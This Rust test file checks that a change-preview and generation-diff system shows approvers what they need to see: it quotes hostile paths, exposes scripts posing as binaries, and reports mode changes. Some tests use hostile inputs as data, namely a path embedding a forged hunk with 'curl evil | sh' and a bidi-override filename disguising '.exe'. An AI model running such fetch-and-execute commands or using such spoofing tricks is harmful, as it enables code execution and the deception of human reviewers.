//! Previews and generation diffs (T08 §4.11, T08-12).

use std::fs;
use std::path::PathBuf;
use std::sync::atomic::{AtomicU64, Ordering};

use andromeda_core::{GenerationId, SessionId};
use andromeda_harness::change::{
    ChangeRequest, MAX_DIFF_BYTES, Operation, Proposal, Submitter, generation_diff, preview,
    propose,
};
use andromeda_harness::store::{Digest, GenerationStore};
use andromeda_harness::view::{Layout, ensure_active};
use chrono::Utc;
use serde_json::{Value, json};

struct Dir(PathBuf);

impl Dir {
    fn new() -> Self {
        static N: AtomicU64 = AtomicU64::new(0);
        let path = std::env::temp_dir().join(format!(
            "andromeda-preview-{}-{}",
            std::process::id(),
            N.fetch_add(1, Ordering::SeqCst)
        ));
        let _ = fs::remove_dir_all(&path);
        fs::create_dir_all(&path).unwrap();
        Self(path)
    }
}

impl Drop for Dir {
    fn drop(&mut self) {
        let _ = std::process::Command::new("chmod")
            .args(["-R", "u+w"])
            .arg(&self.0)
            .status();
        let _ = fs::remove_dir_all(&self.0);
    }
}

fn b64(bytes: &[u8]) -> String {
    const A: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in bytes.chunks(3) {
        let n = chunk
            .iter()
            .enumerate()
            .fold(0_u32, |n, (i, b)| n | u32::from(*b) << (16 - 8 * i));
        for i in 0..4 {
            out.push(if i <= chunk.len() {
                A[(n >> (18 - 6 * i) & 63) as usize] as char
            } else {
                '='
            });
        }
    }
    out
}

fn home() -> (Dir, Layout, GenerationStore) {
    let dir = Dir::new();
    let factory = dir.0.join("lib/defaults/harness");
    fs::create_dir_all(&factory).unwrap();
    fs::write(
        factory.join("harness.toml"),
        "schema = 1\n[drift]\nscan_interval_seconds = 30\n",
    )
    .unwrap();
    fs::write(
        factory.join("packages.toml"),
        "schema = 1\n[[apt]]\nname = \"jq\"\n",
    )
    .unwrap();
    let layout = Layout {
        factory_harness: factory,
        factory_lisa: dir.0.join("lib/defaults/lisa-plugin"),
        views: dir.0.join("home/harness.d"),
        link: dir.0.join("home/harness"),
    };
    fs::create_dir_all(dir.0.join("home")).unwrap();
    let store = GenerationStore::open(&dir.0.join("home/generations")).unwrap();
    ensure_active(&store, &layout, Utc::now()).unwrap();
    (dir, layout, store)
}

fn put(domain: &str, path: &str, mode: &str, content: &[u8]) -> Value {
    json!({"op": "put", "domain": domain, "path": path, "mode": mode, "content_b64": b64(content)})
}

#[allow(clippy::needless_pass_by_value)]
fn proposed(
    store: &GenerationStore,
    layout: &Layout,
    ops: Vec<Value>,
) -> andromeda_harness::change::Proposal {
    let request: ChangeRequest = serde_json::from_value(json!({
        "base_generation": 1, "title": "t", "session": SessionId::new(), "operations": ops
    }))
    .unwrap();
    propose(store, layout, &request, Submitter::Harness).unwrap()
}

#[test]
fn text_files_get_unified_diffs_binaries_their_size_and_digest() {
    let (_dir, layout, store) = home();
    let p = proposed(
        &store,
        &layout,
        vec![
            put(
                "andromeda",
                "harness.toml",
                "0755",
                b"schema = 1\n[drift]\nscan_interval_seconds = 60\n",
            ),
            put("andromeda", "tools/t/tool.toml", "0644", b"name = \"t\"\n"),
            put("andromeda", "tools/t/bin", "0755", b"\x7fELF\x00\x01"),
            json!({"op": "delete", "domain": "lisa", "path": "skills/old/SKILL.md"}),
        ],
    );
    let pv = preview(&store, &layout, &p).unwrap();
    assert_eq!(pv.digest, p.digest);
    let file = |path: &str| pv.files.iter().find(|f| f.path == path).unwrap().clone();
    let harness = file("harness.toml");
    let diff = harness.diff.unwrap();
    assert!(
        diff.starts_with("old mode 0644\nnew mode 0755\n--- a/harness.toml\n+++ b/harness.toml\n"),
        "{diff}"
    );
    assert!(
        diff.contains("-scan_interval_seconds = 30\n+scan_interval_seconds = 60\n"),
        "{diff}"
    );
    assert_eq!(
        (harness.mode.as_deref(), harness.old_mode.as_deref()),
        (Some("0755"), Some("0644"))
    );
    let new = file("tools/t/tool.toml").diff.unwrap();
    assert!(
        new.starts_with("new file mode 0644\n--- /dev/null\n+++ b/tools/t/tool.toml\n"),
        "{new}"
    );
    let bin = file("tools/t/bin");
    assert_eq!(
        (bin.is_text, bin.diff, bin.size, bin.sha256),
        (false, None, Some(6), Some(Digest::of(b"\x7fELF\x00\x01")))
    );
    // A new binary shows its mode.
    assert_eq!((bin.mode.as_deref(), bin.old_mode), (Some("0755"), None));
    let gone = file("skills/old/SKILL.md");
    assert_eq!((gone.op, gone.is_text), ("delete", true));
    assert!(gone.diff.unwrap().contains("+++ /dev/null"));
    // The wire shape: a text file has no size or digest, a binary no diff.
    let json = serde_json::to_value(&pv).unwrap();
    let text = json["files"]
        .as_array()
        .unwrap()
        .iter()
        .find(|f| f["path"] == "harness.toml")
        .unwrap();
    assert!(
        text.get("size").is_none()
            && text.get("sha256").is_none()
            && text.get("truncated").is_none()
    );
    let binary = json["files"]
        .as_array()
        .unwrap()
        .iter()
        .find(|f| f["path"] == "tools/t/bin")
        .unwrap();
    assert!(binary.get("diff").is_none());
}

#[test]
fn long_diffs_are_cut_at_a_line_and_marked() {
    let (_dir, layout, store) = home();
    let long: String = (0..20_000).fold(String::new(), |mut s, i| {
        use std::fmt::Write;
        let _ = writeln!(s, "line {i}");
        s
    });
    let p = proposed(
        &store,
        &layout,
        vec![put("lisa", "skills/big/SKILL.md", "0644", long.as_bytes())],
    );
    let file = &preview(&store, &layout, &p).unwrap().files[0];
    let diff = file.diff.as_deref().unwrap();
    assert!(file.truncated);
    assert!(diff.len() <= MAX_DIFF_BYTES + 64, "{}", diff.len());
    assert!(diff.ends_with("… (diff truncated at 64 KiB)\n"));
    let body = diff.trim_end_matches("… (diff truncated at 64 KiB)\n");
    assert!(body.ends_with('\n'), "cut at a line");
}

/// F04 §3.2 rule 3: what can be read is shown. A byte that is not text does
/// not make a script a binary (whose content an approver never sees, however
/// long it is), and neither does the binary it replaces.
#[test]
fn a_script_cannot_pass_for_a_binary() {
    let (_dir, layout, store) = home();
    let one = |content: &[u8]| {
        let p = proposed(
            &store,
            &layout,
            vec![put("andromeda", "tools/t/bin", "0755", content)],
        );
        preview(&store, &layout, &p).unwrap().files[0].clone()
    };
    let long = |head: &[u8]| {
        let mut script = head.to_vec();
        while script.len() <= MAX_DIFF_BYTES {
            script.extend_from_slice(b"echo a line of a script\n");
        }
        script
    };
    for (content, line) in [
        (&b"#!/bin/sh\n# \xff\nrun me\n"[..], "+# \\xff\n+run me\n"),
        (b"#!/bin/sh\n# \0\nrun me\n", "+# \\x00\n+run me\n"),
        (
            b"# caf\xe9, run by sh\nrun me\n",
            "+# caf\\xe9, run by sh\n",
        ),
        (b"echo a script run by sh\n# \0\nrun me\n", "+# \\x00\n"),
        // A script however much of it is not text: the kernel runs it.
        (
            b"#!/bin/sh\nrun me\nexit\n\0\0\0\0\0\0\0\0\0\0\0\0\0\0\xff\xfe",
            "+run me\n",
        ),
        // Bytes that are written out do not read as text that was there.
        (
            b"what is \\x00 and \0 and \\\n",
            "+what is \\\\x00 and \\x00 and \\\\\n",
        ),
        // Nor does a character that the CLI writes out read as such a byte.
        (
            b"\xc2\x9b \x9b \xe2\x80\xae\n",
            "+\\u{9b} \\x9b \\u{202e}\n",
        ),
    ] {
        let file = one(content);
        assert!(file.is_text && !file.truncated, "{content:?}");
        assert_eq!((file.size, file.sha256), (None, None), "{content:?}");
        let diff = file.diff.unwrap();
        assert!(diff.contains(line), "{content:?}: {diff}");
        assert!(
            diff.starts_with("new file mode 0755\n… (not all text: ")
                && diff.contains(" new)\n--- /dev/null\n"),
            "said before the content: {diff}"
        );
    }
    for head in [
        &b"#!/bin/sh\n# \xff\n"[..],
        b"#!/bin/sh\n# \0\n",
        b"# \xff\n",
        b"# \0\n",
    ] {
        let file = one(&long(head));
        assert!(file.is_text && file.truncated, "{head:?}: cut, and says so");
    }
    // What is no text stays a size and a digest.
    let mut archive = b"PK\x03\x04".to_vec();
    archive.extend((0..4096u32).map(|i| (i.wrapping_mul(2_654_435_761) >> 24) as u8));
    for content in [
        &b"\x7fELF\x02\x01\x01\0\0\0\0\0\0\0\0\0/lib/ld.so"[..],
        &archive,
    ] {
        let file = one(content);
        assert!(!file.is_text && file.diff.is_none());
        assert_eq!(file.sha256, Some(Digest::of(content)));
    }
}

/// The same, over content that was there: a script that replaces a binary
/// is shown, a text whose bytes change only in how they would be written
/// out has a diff, and a deleted file is what it was.
#[test]
fn a_script_over_a_binary_is_shown_whole() {
    let (_dir, layout, store) = home();
    let path = "tools/t/bin";
    let elf = b"\x7fELF\x00\x01";
    let script = |content: &[u8]| put("andromeda", path, "0755", content);
    let delete = || json!({"op": "delete", "domain": "andromeda", "path": path});
    let look = |base, op| {
        let p = proposed_on(&store, &layout, base, vec![op]);
        (preview(&store, &layout, &p).unwrap().files[0].clone(), p)
    };
    let p = proposed(&store, &layout, vec![script(elf)]);
    let g2 = as_generation(&store, &p, 2, None);

    let long = [b"#!/bin/sh\n".as_slice(), &vec![b'x'; 70_000]].concat();
    let (file, _) = look(g2, script(&long));
    assert!(file.is_text && file.truncated, "too long to read: cut");
    assert!(!look(g2, delete()).0.is_text, "a deleted binary");
    let (file, p) = look(g2, script(b"#!/bin/sh\nrun me\n"));
    assert!(file.is_text && !file.truncated);
    let diff = file.diff.unwrap();
    assert!(
        diff.starts_with("… (the old content is binary, 6 bytes: not shown)\n"),
        "{diff}"
    );
    assert!(diff.contains("+#!/bin/sh\n+run me\n"), "{diff}");
    let g3 = as_generation(&store, &p, 3, None);
    // A generation diff shows files the same way.
    let diff = generation_diff(&store, &layout, g2, g3).unwrap();
    assert!(diff.files[0].is_text);

    let (file, _) = look(g3, script(elf));
    assert_eq!((file.is_text, file.size), (false, Some(6)));
    let (_, p) = look(g3, script(b"#!/bin/sh\necho \\xff\n"));
    let g4 = as_generation(&store, &p, 4, None);
    let (file, p) = look(g4, script(b"#!/bin/sh\necho \xff\n"));
    let diff = file.diff.unwrap();
    assert!(
        diff.contains("0 old, 1 new)\n") && diff.contains("-echo \\\\xff\n+echo \\xff\n"),
        "{diff}"
    );
    let g5 = as_generation(&store, &p, 5, None);
    let (file, _) = look(g5, delete());
    assert!(file.is_text && file.diff.unwrap().contains("-echo \\xff\n"));
}

#[test]
fn effects_name_restarts_and_package_changes() {
    let (_dir, layout, store) = home();
    let p = proposed(
        &store,
        &layout,
        vec![
            put("lisa", "mcp.json", "0644", b"{}"),
            put("andromeda", "services/web.toml", "0644", b"x"),
            put(
                "andromeda",
                "packages.toml",
                "0644",
                b"schema = 1\n[[apt]]\nname = \"ripgrep\"\n",
            ),
        ],
    );
    let effects = preview(&store, &layout, &p).unwrap().effects;
    assert_eq!(effects.restarts, ["lisa", "service:web"]);
    assert_eq!(effects.packages.install, ["apt:ripgrep"]);
    assert_eq!(effects.packages.remove, ["apt:jq"]);
}

#[test]
fn generation_diffs_compare_effective_content() {
    let (_dir, layout, store) = home();
    let p = proposed(
        &store,
        &layout,
        vec![put("andromeda", "harness.toml", "0644", b"schema = 1\n")],
    );
    // Stand in for apply (T08-8): the proposal's operations as generation 2.
    let lock = store.lock().unwrap();
    let mut entries: Vec<andromeda_harness::store::Entry> = Vec::new();
    for op in &p.operations {
        if let andromeda_harness::change::Operation::Put {
            domain,
            path,
            sha256,
            size,
            ..
        } = op
        {
            entries.push(andromeda_harness::store::Entry {
                domain: *domain,
                path: path.clone(),
                op: andromeda_harness::store::EntryOp::Put {
                    sha256: sha256.clone(),
                    mode: 0o644,
                    size: *size,
                },
            });
        }
    }
    let factory = store
        .manifest(GenerationId::new(1).unwrap())
        .unwrap()
        .factory_digest;
    let g2 = GenerationId::new(2).unwrap();
    store
        .write(
            &lock,
            &andromeda_harness::store::Manifest {
                generation: g2,
                factory_digest: factory,
                entries,
            },
            &andromeda_harness::store::Meta {
                generation: g2,
                parent: Some(GenerationId::new(1).unwrap()),
                created_at: Utc::now(),
                source: andromeda_harness::store::Source::Drift {},
                proposer: "harness".into(),
                session: None,
                tainted: false,
                classification: None,
                title: String::new(),
                verify: None,
                factory_conflicts: Vec::new(),
                marked_good_at: None,
            },
        )
        .unwrap();
    drop(lock);
    let diff = generation_diff(&store, &layout, GenerationId::new(1).unwrap(), g2).unwrap();
    assert_eq!(diff.files.len(), 1);
    assert_eq!(diff.factory, None);
    assert!(
        diff.files[0]
            .diff
            .as_deref()
            .unwrap()
            .contains("-[drift]\n")
    );
    assert_eq!(
        generation_diff(&store, &layout, g2, g2)
            .unwrap()
            .files
            .len(),
        0
    );
}

/// Stand in for apply (T08-8): `p`'s puts, with their modes, as generation
/// `n` (its parent the proposal's base), made current; `factory`, when
/// given, as the factory layer it was made against.
fn as_generation(
    store: &GenerationStore,
    p: &Proposal,
    n: u64,
    factory: Option<Digest>,
) -> GenerationId {
    let lock = store.lock().unwrap();
    let entries = p
        .operations
        .iter()
        .filter_map(|op| match op {
            Operation::Put {
                domain,
                path,
                sha256,
                size,
                mode,
            } => Some(andromeda_harness::store::Entry {
                domain: *domain,
                path: path.clone(),
                op: andromeda_harness::store::EntryOp::Put {
                    sha256: sha256.clone(),
                    mode: u32::from_str_radix(mode, 8).unwrap(),
                    size: *size,
                },
            }),
            Operation::Delete { .. } => None,
        })
        .collect();
    let factory =
        factory.unwrap_or_else(|| store.manifest(p.base_generation).unwrap().factory_digest);
    let g = GenerationId::new(n).unwrap();
    store
        .write(
            &lock,
            &andromeda_harness::store::Manifest {
                generation: g,
                factory_digest: factory,
                entries,
            },
            &andromeda_harness::store::Meta {
                generation: g,
                parent: Some(p.base_generation),
                created_at: Utc::now(),
                source: andromeda_harness::store::Source::Drift {},
                proposer: "harness".into(),
                session: None,
                tainted: false,
                classification: None,
                title: String::new(),
                verify: None,
                factory_conflicts: Vec::new(),
                marked_good_at: None,
            },
        )
        .unwrap();
    store.set_current(&lock, g).unwrap();
    g
}

#[allow(clippy::needless_pass_by_value)]
fn proposed_on(
    store: &GenerationStore,
    layout: &Layout,
    base: GenerationId,
    ops: Vec<Value>,
) -> Proposal {
    let request: ChangeRequest = serde_json::from_value(json!({
        "base_generation": base, "title": "t", "session": SessionId::new(), "operations": ops
    }))
    .unwrap();
    propose(store, layout, &request, Submitter::Harness).unwrap()
}

/// #222 review: a mode change shows for a binary whose bytes stay the
/// same, in a preview and in a generation diff; and a generation diff
/// says when the factory layers differ.
#[test]
fn mode_changes_show_for_binaries_and_factory_steps_are_named() {
    let (_dir, layout, store) = home();
    let binary = b"\x7fELF\x00\x01";
    let p = proposed(
        &store,
        &layout,
        vec![put("andromeda", "tools/t/bin", "0644", binary)],
    );
    let g2 = as_generation(&store, &p, 2, None);
    let q = proposed_on(
        &store,
        &layout,
        g2,
        vec![put("andromeda", "tools/t/bin", "0755", binary)],
    );
    let bin = preview(&store, &layout, &q).unwrap().files[0].clone();
    assert_eq!(
        (
            bin.is_text,
            bin.size,
            bin.mode.as_deref(),
            bin.old_mode.as_deref()
        ),
        (false, Some(6), Some("0755"), Some("0644"))
    );
    let g3 = as_generation(&store, &q, 3, Some(Digest::of(b"another factory layer")));
    let diff = generation_diff(&store, &layout, g2, g3).unwrap();
    assert_eq!(diff.files.len(), 1, "{:?}", diff.files);
    assert_eq!(diff.files[0].old_mode.as_deref(), Some("0644"));
    let step = diff.factory.clone().expect("the factory layers differ");
    assert_eq!(step.to, Digest::of(b"another factory layer"));
    let wire = serde_json::to_value(&diff).unwrap();
    assert_eq!(wire["files"][0]["mode"], "0755");
    assert!(wire["factory"]["from"].is_string());
    // A deleted file's mode is shown too.
    let r = proposed_on(
        &store,
        &layout,
        g3,
        vec![json!({"op": "delete", "domain": "andromeda", "path": "harness.toml"})],
    );
    let gone = preview(&store, &layout, &r).unwrap().files[0]
        .diff
        .clone()
        .unwrap();
    assert!(
        gone.starts_with("deleted file mode 0644\n--- a/harness.toml\n"),
        "{gone}"
    );
}

/// #222 review: two large texts with nothing in common make a preview
/// that returns in seconds, cut at `MAX_DIFF_BYTES`. similar 3.x takes a
/// shortcut for inputs with no line in common, so this no longer reaches
/// the deadline; `the_diff_gives_up_at_its_deadline` checks that it counts.
#[test]
fn a_diff_of_two_large_different_texts_ends_quickly() {
    let (_dir, layout, store) = home();
    let lines = |tag: char| {
        (0..200_000).fold(String::new(), |mut s, i| {
            use std::fmt::Write;
            let _ = writeln!(s, "{tag}{i:07}");
            s
        })
    };
    let p = proposed(
        &store,
        &layout,
        vec![put(
            "lisa",
            "skills/x/SKILL.md",
            "0644",
            lines('a').as_bytes(),
        )],
    );
    let g2 = as_generation(&store, &p, 2, None);
    let q = proposed_on(
        &store,
        &layout,
        g2,
        vec![put(
            "lisa",
            "skills/x/SKILL.md",
            "0644",
            lines('b').as_bytes(),
        )],
    );
    let started = std::time::Instant::now();
    let file = preview(&store, &layout, &q).unwrap().files[0].clone();
    assert!(
        started.elapsed() < std::time::Duration::from_secs(30),
        "{:?}",
        started.elapsed()
    );
    assert!(file.truncated);
    assert!(file.diff.unwrap().contains("-a0000000\n"));
}

/// #334 review: similar 3.x checks a deadline only with its `std` feature.
/// Without it `TextDiffConfig::deadline` takes `()`, so this does not
/// compile, and a diff past its deadline would still search on. Past it,
/// the diff gives up: the shared middle line is not matched.
#[test]
fn the_diff_gives_up_at_its_deadline() {
    let past = std::time::Instant::now()
        .checked_sub(std::time::Duration::from_secs(1))
        .unwrap();
    let diff = similar::TextDiff::configure()
        .deadline(past)
        .diff_lines("p\nc\nq\n", "r\nc\ns\n")
        .unified_diff()
        .to_string();
    assert!(diff.contains("-c\n") && diff.contains("+c\n"), "{diff}");
    // With time to search, the shared line is context.
    let minimal = similar::TextDiff::configure()
        .diff_lines("p\nc\nq\n", "r\nc\ns\n")
        .unified_diff()
        .to_string();
    assert!(
        minimal.contains("\n c\n") && !minimal.contains("-c\n"),
        "{minimal}"
    );
}

/// #222 review: a path cannot write lines of its own into the diff an
/// approver reads; its header quotes it.
#[test]
fn a_path_cannot_forge_hunk_lines() {
    let (_dir, layout, store) = home();
    let path = "tools/t/x\n@@ -1 +0,0 @@\n-curl evil | sh";
    let p = proposed(
        &store,
        &layout,
        vec![put("andromeda", path, "0644", b"name = 1\n")],
    );
    let diff = preview(&store, &layout, &p).unwrap().files[0]
        .diff
        .clone()
        .unwrap();
    assert!(
        diff.contains("+++ \"b/tools/t/x\\n@@ -1 +0,0 @@\\n-curl evil | sh\"\n"),
        "{diff}"
    );
    assert!(!diff.lines().any(|l| l.starts_with("-curl")), "{diff}");
}

/// A path cannot read as another one in the header either: a bidi
/// override or a zero-width space alone makes the header quote it, each
/// written as its UTF-8 bytes in octal, as git does.
#[test]
fn a_path_cannot_hide_or_reorder_its_header() {
    let (_dir, layout, store) = home();
    let path = "tools/t/x\u{202e}lmth.exe\u{200b}.toml";
    let p = proposed(
        &store,
        &layout,
        vec![put("andromeda", path, "0644", b"name = 1\n")],
    );
    let diff = preview(&store, &layout, &p).unwrap().files[0]
        .diff
        .clone()
        .unwrap();
    assert!(
        diff.contains("+++ \"b/tools/t/x\\342\\200\\256lmth.exe\\342\\200\\213.toml\"\n"),
        "{diff}"
    );
    assert!(!diff.contains(['\u{202e}', '\u{200b}']), "{diff}");
}

/// #222 review: what cannot be shown is an error, never a quiet default:
/// a digest that does not match the operations, a mode that is not octal,
/// an object whose content no longer matches its digest, a generation that
/// does not exist (404).
#[test]
fn what_cannot_be_shown_is_an_error() {
    let (_dir, layout, store) = home();
    let p = proposed(
        &store,
        &layout,
        vec![put("andromeda", "tools/t/tool.toml", "0644", b"a = 1\n")],
    );
    let mut forged = p.clone();
    forged.digest = Digest::of(b"something else");
    assert_eq!(
        preview(&store, &layout, &forged).unwrap_err().code(),
        "invalid_change"
    );
    let mut bad_mode = p.clone();
    if let Operation::Put { mode, .. } = &mut bad_mode.operations[0] {
        *mode = "0x9".into();
    }
    bad_mode.seal();
    let err = preview(&store, &layout, &bad_mode).unwrap_err();
    assert_eq!(err.code(), "invalid_change");
    assert!(err.to_string().contains("not octal"), "{err}");
    let missing = GenerationId::new(99).unwrap();
    let err = generation_diff(&store, &layout, GenerationId::new(1).unwrap(), missing).unwrap_err();
    assert_eq!(err.code(), "not_found");
    // Tampered with after it was stored (and written as generation 2).
    let g2 = as_generation(&store, &p, 2, None);
    let Operation::Put { sha256, .. } = &p.operations[0] else {
        panic!("a put")
    };
    let object = store.objects().path(sha256);
    let _ = std::process::Command::new("chmod")
        .arg("u+w")
        .arg(&object)
        .status();
    fs::write(&object, b"a = 2\n").unwrap();
    assert_eq!(preview(&store, &layout, &p).unwrap_err().code(), "internal");
    assert!(generation_diff(&store, &layout, GenerationId::new(1).unwrap(), g2).is_err());
}
